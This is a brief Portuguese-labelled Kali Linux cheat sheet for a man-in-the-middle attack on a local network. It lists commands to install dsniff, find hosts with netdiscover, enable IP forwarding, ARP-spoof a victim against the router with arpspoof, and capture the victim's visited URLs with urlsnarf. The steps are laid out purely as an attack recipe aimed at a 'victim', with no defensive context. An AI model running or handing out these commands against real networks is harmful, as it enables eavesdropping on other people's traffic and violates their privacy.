CAPTURA DO IP DA VITIMA

kali@kali:~$ apt-get install dsniff
kali@kali:~$ sudo netdiscover
kali@kali:~$ echo 1 > /proc/sys/net/ipv4/ip_forward

ENGANAR O ROTEADOR
arpspoof -i eth0 -t <VICTIM_IP> <ROUTER_IP>

EXTRAIR URLs
kali@kali:~$ urlsnarf -i eth0
